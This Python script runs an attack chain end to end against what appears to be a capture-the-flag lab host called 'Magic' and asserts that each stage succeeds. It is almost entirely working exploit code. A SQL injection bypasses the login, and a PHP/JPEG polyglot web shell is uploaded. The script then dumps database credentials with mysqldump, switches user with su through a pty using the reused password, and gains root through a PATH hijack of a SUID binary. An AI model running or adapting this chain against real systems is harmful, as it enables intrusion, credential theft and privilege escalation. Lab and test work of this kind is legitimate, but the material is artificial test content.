#!/usr/bin/env python3
"""Exercise the real Magic HTTP-to-root attack path from an external client."""
import os
import re
import shlex

import requests

BASE = os.environ.get("TARGET_URL", "http://magic-target").rstrip("/")
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
BEGIN = b"__TTP_COMMAND_BEGIN__"
END = b"__TTP_COMMAND_END__"

def require(condition, message):
    if not condition:
        raise AssertionError(message)

session = requests.Session()
response = session.get(BASE + "/", timeout=20)
require(response.status_code == 200 and "Image archive" in response.text, "Public gallery is unavailable")

login = session.post(
    BASE + "/login.php",
    data={"username": "admin' OR '1'='1' -- ", "password": "not-the-password"},
    allow_redirects=False,
    timeout=20,
)
require(
    login.status_code in (302, 303)
    and "upload.php" in login.headers.get("Location", ""),
    "SQL injection did not bypass login",
)
upload_page = session.get(BASE + "/upload.php", timeout=20)
require(
    upload_page.status_code == 200 and "Add a photograph" in upload_page.text,
    "Authenticated upload page is unavailable",
)
print("PASS: unauthenticated SQL injection login bypass")

photo = session.get(BASE + "/assets/images/pic01.jpg", timeout=20)
require(
    photo.status_code == 200 and photo.content.startswith(b"\xff\xd8\xff"),
    "Seeded JPEG is unavailable",
)
payload = (
    photo.content
    + b'\n<?php if (isset($_GET["cmd"])) { '
    + b'echo "__TTP_COMMAND_BEGIN__"; '
    + b'passthru($_GET["cmd"]); '
    + b'echo "__TTP_COMMAND_END__"; } ?>'
)
upload = session.post(
    BASE + "/upload.php",
    files={"image": ("magic.php.jpg", payload, "image/jpeg")},
    timeout=30,
)
require(
    upload.status_code == 200 and "Upload complete" in upload.text,
    "PHP/JPEG polyglot upload was rejected",
)
shell_url = BASE + "/images/uploads/magic.php.jpg"

def web_command(command):
    result = session.get(shell_url, params={"cmd": command}, timeout=30)
    require(result.status_code == 200, "Uploaded PHP handler returned HTTP " + str(result.status_code))
    start = result.content.find(BEGIN)
    end = result.content.find(END, start + len(BEGIN))
    require(start >= 0 and end >= 0, "Uploaded file did not execute the PHP command handler")
    return result.content[start + len(BEGIN):end].decode("utf-8", errors="replace")

identity = web_command("id")
require(
    re.search(r"uid=\d+\(www-data\)", identity) is not None,
    "Uploaded PHP did not execute as www-data",
)
web_flag = web_command("cat /var/www/Magic-private/web.flag")
require(EXPECTED_WEB in web_flag, "Web Flag could not be read through the uploaded PHP shell")
print("PASS: real image upload reaches PHP execution as www-data and reads Web Flag")

database_config = web_command("cat /var/www/Magic/db.php5")
db_user_match = re.search(r"\$dbUsername\s*=\s*'([^']+)'", database_config)
db_pass_match = re.search(r"\$dbUserPassword\s*=\s*'([^']+)'", database_config)
require(
    db_user_match is not None and db_pass_match is not None,
    "Database credentials were not recoverable from the application config",
)
db_user, db_password = db_user_match.group(1), db_pass_match.group(1)
dump_command = (
    "mysqldump --no-create-info --skip-extended-insert "
    f"-u {shlex.quote(db_user)} -p{shlex.quote(db_password)} Magic login 2>&1"
)
dump = web_command(dump_command)
admin_password_match = re.search(r"\(1,'admin','([^']+)'\)", dump)
require(admin_password_match is not None, "mysqldump did not expose the seeded admin credential")
user_password = admin_password_match.group(1)
print("PASS: application DB credentials and reused system-account password recovered")

inner = """set -eu
echo '[theseus identity]'
id
echo '[User Flag]'
cat /home/theseus/user.txt
test "$(stat -c '%U:%G:%a' /bin/sysinfo)" = "root:users:4750"
mkdir -p /tmp/magic-path
printf '%s\\n' '#!/bin/sh' 'id' '/bin/cat /root/root.txt' > /tmp/magic-path/lshw
chmod 0755 /tmp/magic-path/lshw
echo '[SUID sysinfo]'
PATH=/tmp/magic-path:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin /bin/sysinfo
"""
remote_script = (
    "import os, pty, select, sys, time\n"
    + "inner = " + repr(inner) + "\n"
    + "password = " + repr(user_password) + "\n"
    + "pid, fd = pty.fork()\n"
    + "if pid == 0:\n"
    + "    os.execvp('su', ['su', '-s', '/bin/bash', '-c', inner, 'theseus'])\n"
    + "buf = bytearray()\n"
    + "sent = False\n"
    + "status = None\n"
    + "deadline = time.time() + 30\n"
    + "while time.time() < deadline:\n"
    + "    ready, _, _ = select.select([fd], [], [], 0.2)\n"
    + "    if ready:\n"
    + "        try: chunk = os.read(fd, 4096)\n"
    + "        except OSError: chunk = b''\n"
    + "        if chunk:\n"
    + "            buf.extend(chunk)\n"
    + "            if not sent and b'Password:' in buf:\n"
    + "                os.write(fd, password.encode() + b'\\n')\n"
    + "                sent = True\n"
    + "    waited, status = os.waitpid(pid, os.WNOHANG)\n"
    + "    if waited:\n"
    + "        while True:\n"
    + "            ready, _, _ = select.select([fd], [], [], 0.1)\n"
    + "            if not ready: break\n"
    + "            try: chunk = os.read(fd, 4096)\n"
    + "            except OSError: break\n"
    + "            if not chunk: break\n"
    + "            buf.extend(chunk)\n"
    + "        break\n"
    + "if status is None:\n"
    + "    os.kill(pid, 9)\n"
    + "    _, status = os.waitpid(pid, 0)\n"
    + "sys.stdout.buffer.write(buf)\n"
    + "sys.exit(os.WEXITSTATUS(status) if os.WIFEXITED(status) else 128)\n"
)
privilege_output = web_command("python3 -c " + shlex.quote(remote_script))
require(
    re.search(r"uid=\\d+\\(theseus\\)", privilege_output) is not None and EXPECTED_USER in privilege_output,
    "su did not reach theseus or the User Flag was unreadable: " + privilege_output[-2000:],
)
require(
    "uid=0(root)" in privilege_output and EXPECTED_ROOT in privilege_output,
    "SUID PATH hijack did not execute as root or read the Root Flag: " + privilege_output[-2000:],
)


print("PASS: www-data -> theseus -> SUID PATH hijack -> root Flag")
print("PASS: complete Magic external-player attack chain")
